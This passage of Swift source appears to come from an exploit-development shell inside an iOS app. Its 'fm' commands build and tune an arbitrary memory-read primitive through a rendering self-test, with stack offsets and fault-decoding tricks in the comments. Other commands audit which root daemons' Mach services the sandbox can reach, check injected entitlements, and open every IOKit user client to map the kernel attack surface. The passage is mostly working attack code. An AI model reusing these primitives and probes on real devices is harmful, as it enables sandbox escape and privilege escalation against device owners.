                                               meshBase: 0, recordsPtrRel: -760,
                                               capBytes: cap)
        }
        if args.first == "fmr" {
            // fmr <+/-OFFSETHEX> — self-consistent arbitrary-qword read on the
            // validated runFM2Write frame (leak→draw fp = 0x970 on this build).
            // [mesh+0x50] = fp+OFFSET, so records[6] = *(fp+OFFSET+0x30) is read
            // and dereferenced: `far` *is* the qword at fp+OFFSET+0x30. OFFSET is
            // signed and fp-relative, so it survives the per-command thread-stack
            // move that defeats the absolute fm16 form.
            let raw = args.count > 1 ? args[1] : "0"
            let neg = raw.hasPrefix("-")
            let mag = hex(neg ? String(raw.dropFirst()) : raw) ?? 0
            let rel = neg ? -Int64(bitPattern: mag) : Int64(bitPattern: mag)
            return ShadingSelftest.runFM2Write(marker: 0x0000414243444546,
                                               bound: 0x101, paramsSlot: 85,
                                               count: 3, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: 1,
                                               recordsPtrRel: rel)
        }
        if args.first == "fm16" {
            // fm16 ADDR [BOUND] — absolute-address read: [mesh+0x50]=ADDR, so
            // far = *(ADDR + 0x30) (index 6).
            let a: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0) : 0
            let bd: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: sc,
                                               recordsPtr: a)
        }
        if args.first == "fm15" {
            // fm15 REL [BOUND] — two-level read: [mesh+0x50] = fp+REL, so the
            // copy loop's src = *(fp+REL + 8*i) for record index i. The fault
            // time `far` is the qword stored at the target, which both
            // demonstrates an arbitrary read and pins down the surviving loop
            // index (REL=-0x2c8: marker => index 0, 1.0 => index 6).
            let rel: Int64 = args.count > 1 ? (Int64(args[1]) ?? 0) : 0
            let bd: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            // SCALE makes the src address = scale * qword: any value > 2^31
            // times 2^16 lands outside the 47-bit user VA, so a mapped
            // pointer still faults and `far >> shift` recovers it exactly.
            let sc: UInt64 = args.count > 3 ? (hex(args[3]) ?? 1) : 1
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: 0x970,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: 7, meshScale: sc,
                                               recordsPtrRel: rel)
        }
        if args.first == "fm14" {
            // fm14 SCALE BASE BOUND RECSLOT [PTRSCALE] [FPOFF] — override mesh
            // field values so the phase-2 src arithmetic is measured, not
            // assumed. Records array is out[60..69] (all 7*slot(36) plants).
            let sc: UInt64 = args.count > 1 ? (hex(args[1]) ?? 1) : 1
            let bs: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0) : 0
            let bd: UInt64 = args.count > 3 ? (hex(args[3]) ?? 0x101) : 0x101
            let rs: Int    = args.count > 4 ? Int(hex(args[4]) ?? 60) : 60
            let ps: UInt64 = args.count > 5 ? (hex(args[5]) ?? 7) : 7
            let o: UInt64  = args.count > 6 ? (hex(args[6]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: bd, paramsSlot: 85,
                                               count: 1, fpOff: o,
                                               spanBytes: 0x4000, safeRecords: true,
                                               ptrScale: ps, meshScale: sc,
                                               meshBase: bs, recordsSlot: rs)
        }
        if args.first == "fm13" {
            // fm13 [VARIANT] [BOUND] [COUNT] [SPAN] [FPOFF] — ramp-shape probe.
            // out[60] is a small unmapped pointer, so a fault == "phase 2 ran";
            // the variant only changes how the nine out[36..44] values vary.
            let v: Int    = args.count > 1 ? Int(hex(args[1]) ?? 0) : 0
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, rampCode: v)
        }
        if args.first == "fm12" {
            // fm12 [N] [BOUND] [COUNT] [SPAN] [FPOFF] — N of the nine
            // out[36..44] slots carry the marker, the rest graded magnitudes.
            // Threshold search for "phase 2 runs and reads the aliased
            // records array".
            let n: Int    = args.count > 1 ? Int(hex(args[1]) ?? 9) : 9
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, gradeMode: true,
                                               markerCount: n)
        }
        if args.first == "fm11" {
            // fm11 [BOUND] [COUNT] [SPAN] [FPOFF] — graded-magnitude probe:
            // nine values of increasing size in out[36..44], dumped at the
            // fault, to locate the divide-by-7 stage in the decode pipeline.
            let b: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x101) : 0x101
            let c: Int    = args.count > 2 ? Int(hex(args[2]) ?? 1) : 1
            let s: Int    = args.count > 3 ? Int(hex(args[3]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 4 ? (hex(args[4]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7, gradeMode: true)
        }
        if args.first == "fm10" {
            // fm10 [MARKER] [BOUND] [COUNT] [SPAN] [FPOFF] — fm8 with the
            // pointer plants scaled by 7 (7*X decodes to X in the divided
            // array), so the copy loop's src values are the intended
            // addresses instead of X/7.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x414243444546) : 0x414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? Int(hex(args[3]) ?? 1) : 1
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true,
                                               ptrScale: 7)
        }
        if args.first == "fm8" {
            // fm8 [MARKERHEX] [BOUNDHEX] [COUNT] [SPANHEX] — fm6 with
            // records[3..7] pointed at the mapped src window so a render that
            // overshoots the count slot still survives and journals a snapshot.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? (Int(args[3]) ?? 3) : 3
            let s: Int    = args.count > 4 ? Int(hex(args[4]) ?? 0x4000) : 0x4000
            let o: UInt64 = args.count > 5 ? (hex(args[5]) ?? 0x970) : 0x970
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o,
                                               spanBytes: s, safeRecords: true)
        }
        if args.first == "fm6" {
            // fm6 [MARKERHEX] [BOUNDHEX] [COUNT] [FPOFFHEX] [SPANHEX]
            // fm2 with params_base=slot(85). FPOFF defaults to the measured
            // 0x840 (fp_draw = leak - 0x840); SPAN widens the post-draw scan.
            let m: UInt64 = args.count > 1 ? (hex(args[1]) ?? 0x0000414243444546)
                                           : 0x0000414243444546
            let b: UInt64 = args.count > 2 ? (hex(args[2]) ?? 0x101) : 0x101
            let c: Int    = args.count > 3 ? (Int(args[3]) ?? 3) : 3
            let o: UInt64 = args.count > 4 ? (hex(args[4]) ?? 0x840) : 0x840
            let s: Int    = args.count > 5 ? Int(hex(args[5]) ?? 0x4000) : 0x4000
            return ShadingSelftest.runFM2Write(marker: m, bound: b, paramsSlot: 85,
                                               count: c, fpOff: o, spanBytes: s)
        }
        let base: UInt64?
        if args.count > 0, args[0] != "-", args[0] != "none" {
            base = hex(args[0])
        } else {
            base = nil
        }
        let count: UInt64 = args.count > 1 ? (UInt64(args[1]) ?? 3) : 3
        let baseSlot = args.count > 2 ? (Int(args[2]) ?? 93) : 93
        let r = args.count > 3 ? (Int(args[3]) ?? 95) : 95
        let pad = args.count > 4 ? (Int(args[4]) ?? 100) : 100
        let save = args.last != "nosave"
        return ShadingSelftest.run(baseBits: base, count: count,
                                  baseSlot: baseSlot, meshBits: nil,
                                  meshSlot: 95, r: r, pad: pad,
                                  saveBitmap: save)
    }

    private func cmdUname(args: [String]) -> String {
        func s(_ name: String) -> String {
            var size = 0
            guard sysctlbyname(name, nil, &size, nil, 0) == 0, size > 0 else { return "?" }
            var buf = [UInt8](repeating: 0, count: size)
            guard sysctlbyname(name, &buf, &size, nil, 0) == 0 else { return "?" }
            return String(decoding: buf.prefix(size).filter { $0 != 0 }, as: UTF8.self)
        }
        // sysctlbyname instead of raw utsname offsets — the utsname char
        // arrays come back mangled through the Swift tuple import.
        if args.contains("-a") {
            return "\(s("kern.ostype")) \(s("kern.hostname")) \(s("kern.osrelease")) " +
                   "\(s("kern.version")) \(s("hw.machine"))\n"
        }
        return s("kern.ostype") + "\n"
    }

    private func cmdLS(args: [String]) -> String {
        let fm = FileManager.default
        let long = args.contains("-l")
        let path = resolve(args.first { !$0.hasPrefix("-") } ?? ".")
        // opendir() first: it sets errno on failure, whereas
        // FileManager.contentsOfDirectory throws an NSError and leaves
        // errno untouched — the old message could print a stale "(errno 0)"
        // for a directory that plainly does not exist.
        guard let dir = opendir(path) else {
            return "ls: \(path): \(String(cString: strerror(errno)))\n"
        }
        closedir(dir)
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return "ls: \(path): cannot enumerate directory\n"
        }
        let names = entries.sorted()
        if !long {
            return names.isEmpty ? "" : names.joined(separator: "\n") + "\n"
        }
        let df = DateFormatter()
        df.dateFormat = "MMM d HH:mm"
        df.locale = Locale(identifier: "en_US_POSIX")
        var lines: [String] = []
        for name in names {
            let full = path + "/" + name
            guard let attrs = try? fm.attributesOfItem(atPath: full) else { continue }
            let type = attrs[.type] as? FileAttributeType ?? .typeUnknown
            let perms = (attrs[.posixPermissions] as? Int) ?? 0
            let size = (attrs[.size] as? Int) ?? 0
            let date = (attrs[.modificationDate] as? Date) ?? Date()
            let typeChar: String
            switch type {
            case .typeDirectory: typeChar = "d"
            case .typeSymbolicLink: typeChar = "l"
            default: typeChar = "-"
            }
            var mode = typeChar
            for shift in [6, 3, 0] {
                let tri = (perms >> shift) & 0o7
                mode += (tri & 4 != 0 ? "r" : "-") + (tri & 2 != 0 ? "w" : "-") +
                        (tri & 1 != 0 ? "x" : "-")
            }
            lines.append("\(mode) \(String(format: "%8d", size)) \(df.string(from: date)) \(name)")
        }
        return lines.isEmpty ? "" : lines.joined(separator: "\n") + "\n"
    }

    private func cmdCat(args: [String]) {
        guard !args.isEmpty else { emit("cat: missing file operand\n"); return }
        for arg in args {
            let path = resolve(arg)
            // open() first for an accurate errno; FileHandle(forReadingAtPath:)
            // returns nil without setting errno.
            let fd = open(path, O_RDONLY)
            guard fd >= 0 else {
                emit("cat: \(path): \(String(cString: strerror(errno)))\n")
                continue
            }
            // Not a failable initializer on this SDK: fd ownership passes to
            // the FileHandle, and the `defer` below closes it.
            let fh = FileHandle(fileDescriptor: fd, closeOnDealloc: false)
            defer { try? fh.close() }
            var total = 0
            while isAlive, total < 512 * 1024 {
                guard let chunk = try? fh.read(upToCount: 65536), !chunk.isEmpty else { break }
                onData?(chunk)
                total += chunk.count
            }
        }
    }

    private func cmdPS() -> String {
        // sysctl(KERN_PROC_ALL) is EPERM inside the app container; use the
        // libproc enumeration instead.
        let bufCount = 4096
        var pids = [pid_t](repeating: 0, count: bufCount)
        let n = c_proc_listallpids(&pids, Int32(bufCount * MemoryLayout<pid_t>.stride))
        guard n > 0 else {
            return "ps: process list unavailable (errno \(errno) — the container " +
                   "sandbox denies process enumeration; readable after stage C)\n"
        }
        let sorted = pids.prefix(Int(n)).sorted()
        var lines: [String] = []
        // libproc caps the result at the buffer size; say so rather than
        // silently presenting a short list as the whole process table.
        if Int(n) >= bufCount {
            lines.append("ps: process table larger than the \(bufCount)-entry " +
                         "buffer — list truncated")
        }
        lines.append("    PID    UID  COMMAND")
        for pid in sorted {
            var bsd = proc_bsdshortinfo()
            let ok = c_proc_pidinfo(pid, PROC_PIDT_SHORTBSDINFO, 0, &bsd,
                                    Int32(MemoryLayout<proc_bsdshortinfo>.size))
            let uid: UInt32 = ok == Int32(MemoryLayout<proc_bsdshortinfo>.size)
                ? bsd.pbsd_ruid : 9999
            lines.append(String(format: "%6d %6d  %@", pid, uid, cstr(bsd.pbsd_comm)))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// daemons [root|reach|KW] — inventory the system launchd job table from the
    /// plists the sandbox CAN read, reporting each job's UserName and program.
    /// This is the ground truth for "which process, as which uid, could consume
    /// my file" without libproc (which is EPERM in-container). `root` prints only
    /// uid-0 jobs; a keyword filters on label/program. `reach` additionally
    /// extracts every root job's declared `MachServices` and tests
    /// `bootstrap_look_up2` against each from THIS app's sandbox — the
    /// reachability half of the root-attack-surface audit. Read-only.
    private func cmdDaemons(_ args: [String]) -> String {
        let dirs = ["/System/Library/LaunchDaemons",
                    "/System/Cryptexes/App/System/Library/LaunchDaemons",
                    "/System/Library/LaunchAgents",
                    "/System/Cryptexes/App/System/Library/LaunchAgents"]
        let mode = args.first?.lowercased()
        let wantRoot = mode == "root"
        let reach = mode == "reach"
        let full = mode == "full"
        let kw = (mode).flatMap { ($0 == "root" || $0 == "reach" || $0 == "full") ? nil : $0 }
        struct Job {
            let user: String; let label: String; let prog: String
            let disabled: Bool; let mach: [String]
            let argv: [String]; let env: [String: String]
            let watch: [String]; let queues: [String]
            let runAtLoad: Bool; let keepAlive: Bool
        }
        var jobs: [Job] = []
        var scanned = 0
        for dir in dirs {
            guard let names = try? FileManager.default.contentsOfDirectory(atPath: dir) else { continue }
            for n in names where n.hasSuffix(".plist") {
                let full = dir + "/" + n
                guard let data = FileManager.default.contents(atPath: full),
                      let obj = try? PropertyListSerialization.propertyList(
                          from: data, options: [], format: nil),
                      let d = obj as? [String: Any] else { continue }
                scanned += 1
                let label = (d["Label"] as? String) ?? n
                let user = (d["UserName"] as? String) ?? "root"
                var prog = (d["Program"] as? String) ?? ""
                if prog.isEmpty, let pa = d["ProgramArguments"] as? [String],
                   let first = pa.first { prog = first }
                let disabled = (d["Disabled"] as? Bool) ?? false
                let mach = (d["MachServices"] as? [String: Any]).map { Array($0.keys) } ?? []
                let argv = (d["ProgramArguments"] as? [String]) ?? []
                let env = (d["EnvironmentVariables"] as? [String: String]) ?? [:]
                let watch = (d["WatchPaths"] as? [String]) ?? []
                let queues = (d["QueueDirectories"] as? [String]) ?? []
                let runAtLoad = (d["RunAtLoad"] as? Bool) ?? false
                let keepAlive = (d["KeepAlive"] as? Bool) ?? false
                jobs.append(Job(user: user, label: label, prog: prog,
                                disabled: disabled, mach: mach.sorted(),
                                argv: argv, env: env,
                                watch: watch, queues: queues,
                                runAtLoad: runAtLoad, keepAlive: keepAlive))
            }
        }
        // Collapse the two dirs' duplicates on Label.
        var seen = Set<String>()
        jobs = jobs.filter { seen.insert($0.label).inserted }

        if reach {
            // Reachability oracle: bootstrap_look_up2 for every declared root
            // MachService. KERN_SUCCESS means the sandbox allow-list admits this
            // app — the prerequisite for feeding the root parser anything.
            guard let lib = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else {
                return "daemons reach: dlopen libSystem failed\n"
            }
            defer { dlclose(lib) }
            typealias GetPort = @convention(c) (UInt32, Int32,
                                                UnsafeMutablePointer<UInt32>?) -> Int32
            typealias Lookup = @convention(c) (UInt32, UnsafePointer<CChar>,
                                               UnsafeMutablePointer<UInt32>?,
                                               Int32, UInt64) -> Int32
            typealias Dealloc = @convention(c) (UInt32, UInt32) -> Int32
            guard let fTask = dlsym(lib, "mach_task_self_"),
                  let fGet = dlsym(lib, "task_get_special_port"),
                  let fLook = dlsym(lib, "bootstrap_look_up2"),
                  let fDealloc = dlsym(lib, "mach_port_deallocate") else {
                return "daemons reach: dlsym failed\n"
            }
            let getPort = unsafeBitCast(fGet, to: GetPort.self)
            let look = unsafeBitCast(fLook, to: Lookup.self)
            let dealloc = unsafeBitCast(fDealloc, to: Dealloc.self)
            let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
            var bp: UInt32 = 0
            _ = getPort(task, 4, &bp)
            let roots = jobs.filter { $0.user == "root" }
            var tested = 0
            var hits: [String] = []
            for j in roots {
                for svc in j.mach {
                    tested += 1
                    var port: UInt32 = 0
                    let kr = svc.withCString { look(bp, $0, &port, 0, 0) }
                    if kr == 0 && port != 0 {
                        hits.append("  REACHABLE  \(svc)  [\(j.label)]  \(j.prog)")
                        _ = dealloc(task, port)
                    }
                }
            }
            var out = "daemons reach: \(jobs.count) jobs, \(roots.count) root, "
            out += "bootstrap=0x\(String(bp, radix: 16))\n"
            out += "  root mach services declared: \(tested), reachable: \(hits.count)\n"
            let hitsText = hits.sorted().joined(separator: "\n")
            if !hitsText.isEmpty { out += hitsText + "\n" }
            out += "\n"
            return out
        }

        var counts: [String: Int] = [:]
        for j in jobs { counts[j.user, default: 0] += 1 }
        let summary = counts.sorted { $0.value > $1.value }
            .map { "\($0.key)=\($0.value)" }.joined(separator: " ")

        var shown = jobs.filter { wantRoot ? $0.user == "root" : true }
        if let kw = kw {
            shown = shown.filter { $0.label.lowercased().contains(kw) || $0.prog.lowercased().contains(kw) }
        }
        if full {
            // Only the fields that decide "can my writable file reach this
            // job": the argv beyond argv[0], the environment (DYLD_* is the
            // code-execution key), and the path watchers. 656 jobs is one
            // reply, so this stays compact.
            var o = "daemons full: \(jobs.count) job(s)\n"
            for j in shown.sorted(by: { ($0.user, $0.label) < ($1.user, $1.label) }) {
                var line = "  \(j.user) \(j.label) prog=\(j.prog)"
                if j.argv.count > 1 {
                    line += " argv=[\(j.argv.dropFirst().joined(separator: " "))]"
                }
                if !j.env.isEmpty {
                    line += " env={" + j.env.sorted { $0.key < $1.key }
                        .map { "\($0.key)=\($0.value)" }.joined(separator: " ") + "}"
                }
                if !j.watch.isEmpty { line += " watch=[\(j.watch.joined(separator: " "))]" }
                if !j.queues.isEmpty { line += " queue=[\(j.queues.joined(separator: " "))]" }
                if j.runAtLoad { line += " RunAtLoad" }
                if j.keepAlive { line += " KeepAlive" }
                if j.disabled { line += " [disabled]" }
                o += line + "\n"
            }
            return o
        }
        shown.sort { ($0.user, $0.label) < ($1.user, $1.label) }
        var out = "daemons: scanned \(scanned) plist(s), \(jobs.count) job(s)\n"
        out += "  by user: \(summary)\n"
        out += "  showing \(shown.count)\(wantRoot ? " root" : "") job(s)\n"
        for j in shown {
            out += String(format: "  %-14@ %@%@\n", j.user as NSString, j.label,
                          j.disabled ? "  [disabled]" : "")
            if !j.prog.isEmpty { out += "        \(j.prog)\n" }
            if wantRoot && !j.mach.isEmpty {
                out += "        mach: \(j.mach.joined(separator: " "))\n"
            }
        }
        return out
    }

    /// §3.1 reachability probe [O-in-the-making]: can THIS app container see
    /// (IOServiceGetMatchingService) and open (IOServiceOpen type 0) the
    /// service stacks BYPASS_DESIGN §3.1 rides? Its open item is verbatim:
    /// "client reachability from an arbitrary app is unproven until it is
    /// named" — this names it empirically, reporting the REAL return codes,
    /// whatever they are. Read-only: every handle opened is closed at once.
    /// Reached via dlopen/dlsym (same philosophy as the libproc bridge above:
    /// no bridging header; IOKit's iOS header surface is not app-facing).
    private func cmdEntitlements() -> String {
        // Dump our own process entitlements (AMFI's view at exec time) via
        // SecTaskCopyValueForEntitlement — verifies whether the injected
        // com.apple.applejpegdriver.* keys survived signing/provisioning.
        guard let d = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY),
              let fCreate = dlsym(d, "SecTaskCreateFromSelf"),
              let fCopy = dlsym(d, "SecTaskCopyValueForEntitlement") else {
            return "ent: Security framework symbols missing\n"
        }
        typealias CreateFn = @convention(c) (CFAllocator?, AnyObject?) -> AnyObject?
        typealias CopyFn = @convention(c) (AnyObject, CFString) -> CFTypeRef?
        let create = unsafeBitCast(fCreate, to: CreateFn.self)
        let copy = unsafeBitCast(fCopy, to: CopyFn.self)
        guard let task = create(kCFAllocatorDefault, nil) else { return "ent: SecTaskCreateFromSelf failed\n" }
        var out = "ent (SecTask view of self):\n"
        for key in ["com.apple.applejpegdriver.ajpegtestapp",
                    "com.apple.applejpegdriver.poweron",
                    "get-task-allow",
                    "application-identifier"] {
            if let v = copy(task, key as CFString) {
                out += "  \(key) = \(v)\n"
            } else {
                out += "  \(key) = (absent)\n"
            }
        }
        return out
    }

    /// `reg [NAME] [KEY]` — dump an IOKit service's class, registry path and
    /// properties. Used to read IOUserClientClass / IOUserClientEntitlements
    /// and the provider chain for a matched service without external tools.
    private func cmdRegistry(args: [String]) -> String {
        var full = false
        var rest = args
        if let i = rest.firstIndex(of: "-full") { full = true; rest.remove(at: i) }
        let name = rest.first ?? "H1xANELoadBalancer"
        let key = rest.count > 1 ? rest[1] : nil
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "reg: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fProps = dlsym(kit, "IORegistryEntryCreateCFProperties"),
              let fProp = dlsym(kit, "IORegistryEntryCreateCFProperty"),
              let fPath = dlsym(kit, "IORegistryEntryGetPath"),
              let fClass = dlsym(kit, "IOObjectGetClass") else {
            return "reg: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        // Keep this declaration identical to the IOKit Swift import.  The
        // output dictionary is the second argument; the allocator is third.
        // Passing those two in the opposite order corrupts the CoreFoundation
        // object returned by the kernel registry and can crash the helper.
        typealias PropsFn = @convention(c) (UInt32,
            UnsafeMutablePointer<Unmanaged<CFMutableDictionary>?>?,
            CFAllocator?, UInt32) -> Int32
        typealias PropFn = @convention(c) (UInt32, CFString, UnsafeRawPointer?,
            UInt32) -> Unmanaged<CFTypeRef>?
        typealias PathFn = @convention(c) (UInt32, UnsafeMutablePointer<CChar>?,
            UInt32) -> Int32
        typealias ClassFn = @convention(c) (UInt32,
            UnsafeMutablePointer<CChar>?) -> Int32
        let getProps = unsafeBitCast(fProps, to: PropsFn.self)
        let getProp = unsafeBitCast(fProp, to: PropFn.self)
        let getPath = unsafeBitCast(fPath, to: PathFn.self)
        let getClass = unsafeBitCast(fClass, to: ClassFn.self)

        guard let dict = ioMatch(name) else { return "reg: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict)
        guard svc != 0 else { return "reg: \(name) not present\n" }
        var cname = [CChar](repeating: 0, count: 128)
        let ckr = cname.withUnsafeMutableBufferPointer { getClass(svc, $0.baseAddress) }
        var path = [CChar](repeating: 0, count: 512)
        let pkr = path.withUnsafeMutableBufferPointer {
            getPath(svc, $0.baseAddress, UInt32($0.count))
        }
        var out = ["reg: \(name) → class=\(ckr == 0 ? String(cString: cname) : "?")" +
                   " path=\(pkr == 0 ? String(cString: path) : "?")"]
        if let key {
            let cfKey = key as CFString
            if let v = getProp(svc, cfKey, nil, 0)?.takeRetainedValue() {
                out.append("  \(key) = \(full ? "\(v)" : String(describing: v).prefix(512))")
            } else {
                out.append("  \(key) = (absent)")
            }
            return out.joined(separator: "\n") + "\n"
        }
        var propsRef: Unmanaged<CFMutableDictionary>? = nil
        let pr = getProps(svc, &propsRef, kCFAllocatorDefault, 0)
        guard pr == 0, let props = propsRef?.takeRetainedValue() else {
            return out.joined(separator: "\n") + "\n  (no properties; kr=\(pr))\n"
        }
        let ns = props as NSDictionary as? [String: Any] ?? [:]
        for k in ns.keys.sorted() {
            let v = String(describing: ns[k]!)
            out.append("  \(k) = \(full ? v : String(v.prefix(512)))")
        }
        return out.joined(separator: "\n") + "\n"
    }

    private func cmdSvcScan(args: [String]) -> String {
        // Enumerate every node in the IOService plane and try IOServiceOpen on
        // it, reporting which open and at which types. `probe NAME` and
        // `reg NAME` can only reach a service whose *class* is NAME via
        // IOServiceMatching, but a driver's user-client class is rarely
        // published as its own service, so name matching under-reports the
        // app-reachable set. Walking the live registry and opening each node
        // shows the definitive surface a sandboxed app can drive.
        let showAll = args.contains("all")
        let cap = args.compactMap { Int($0) }.first ?? 20000
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "svcscan: dlopen IOKit failed (errno \(errno))\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGetSvcs = dlsym(kit, "IOServiceGetMatchingServices"),
              let fNext = dlsym(kit, "IOIteratorNext"),
              let fClass = dlsym(kit, "IOObjectGetClass"),
              let fRel = dlsym(kit, "IOObjectRelease"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_") else {
            return "svcscan: IOKit symbols missing via dlsym\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c)
            (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGetSvcs = unsafeBitCast(fGetSvcs, to: (@convention(c)
            (UInt32, UnsafeMutableRawPointer?, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let iterNext = unsafeBitCast(fNext, to: (@convention(c) (UInt32) -> UInt32).self)
        let getClass = unsafeBitCast(fClass, to: (@convention(c)
            (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let objRel = unsafeBitCast(fRel, to: (@convention(c) (UInt32) -> Int32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c)
            (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee

        // Enumerate with IOServiceMatching("IOService") + IOServiceGetMatching
        // Services — the same plane-wide enumeration `ioscensus` uses. The old
        // IORegistryEntryCreateIterator(root, "IOService", recursive) walk did
        // not recurse the whole plane: it returned 180 nodes / 55 classes and
        // never saw IOSurfaceRoot, AppleCLCD2, AGXAcceleratorG14P or
        // H1xANELoadBalancer, while the matching-services walk returns 1000+.
        // The `while scanned < 100` retry never fired because the truncated walk
        // still exceeded 100, so the under-count was reported as if complete.
        // Snapshot first (collect owned ports), open after: publishing a user
        // client mid-walk would otherwise invalidate the iterator.
        var seen = Set<String>()
        var openable: [(String, [UInt32])] = []
        var total = 0
        var ports: [UInt32] = []
        var attempt = 0
        while attempt < 4 && ports.isEmpty {
            attempt += 1
            guard let dict = "IOService".withCString({ ioMatch($0) }) else { break }
            var it: UInt32 = 0
            let gkr = ioGetSvcs(0, dict as UnsafeMutableRawPointer?, &it)
            if gkr != 0 || it == 0 { break }
            var scanned = 0
            while scanned < cap {
                let e = iterNext(it)
                if e == 0 { break }
                scanned += 1
                ports.append(e)
            }
            _ = objRel(it)
        }
        for e in ports {
            var cbuf = [CChar](repeating: 0, count: 256)
            let ckr2 = cbuf.withUnsafeMutableBufferPointer { getClass(e, $0.baseAddress) }
            let cname = ckr2 == 0 ? String(cString: cbuf) : "?"
            total += 1
            if seen.count < 4000 && !seen.contains(cname) {
                seen.insert(cname)
                var types: [UInt32] = []
                for t in 0..<8 {
                    var conn: UInt32 = 0
                    if ioOpen(e, task, UInt32(t), &conn) == 0 {
                        types.append(UInt32(t))
                        _ = ioClose(conn)
                    }
                }
                if !types.isEmpty { openable.append((cname, types)) }
            }
            _ = objRel(e)
        }
        var out = "svcscan: scanned \(total) nodes, \(seen.count) unique classes (attempts \(attempt))\n"
        out += "OPENABLE (\(openable.count)):\n"
        for (name, types) in openable.sorted(by: { $0.0 < $1.0 }) {
            out += "  \(name)  types=[\(types.map { String($0) }.joined(separator: ","))]\n"
        }
        if showAll {
            out += "all classes (\(seen.count)):\n"
            for name in seen.sorted() { out += "  \(name)\n" }
        }
        return out
    }

    // The class-name matcher can select a provider instance that is not the
    // openable AVE node. Walk the live registry, select the exact
    // AppleAVE2Driver class node, force type 1, and exercise the two measured
    // AppleAVE2UserClient dispatch tables with zeroed, exact-size structs.
    private func cmdAVEUserClientProbe() -> String {
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY)
        else { return "aveuc: dlopen IOKit failed\n" }
        defer { dlclose(kit) }
        guard let pRoot = dlsym(kit, "IORegistryGetRootEntry"),
              let pIter = dlsym(kit, "IORegistryEntryCreateIterator"),
              let pNext = dlsym(kit, "IOIteratorNext"),
              let pClass = dlsym(kit, "IOObjectGetClass"),
              let pOpen = dlsym(kit, "IOServiceOpen"),
              let pClose = dlsym(kit, "IOServiceClose"),
              let pRel = dlsym(kit, "IOObjectRelease"),
              let pTask = dlsym(kit, "mach_task_self_"),
              let pStruct = dlsym(kit, "IOConnectCallStructMethod") else {
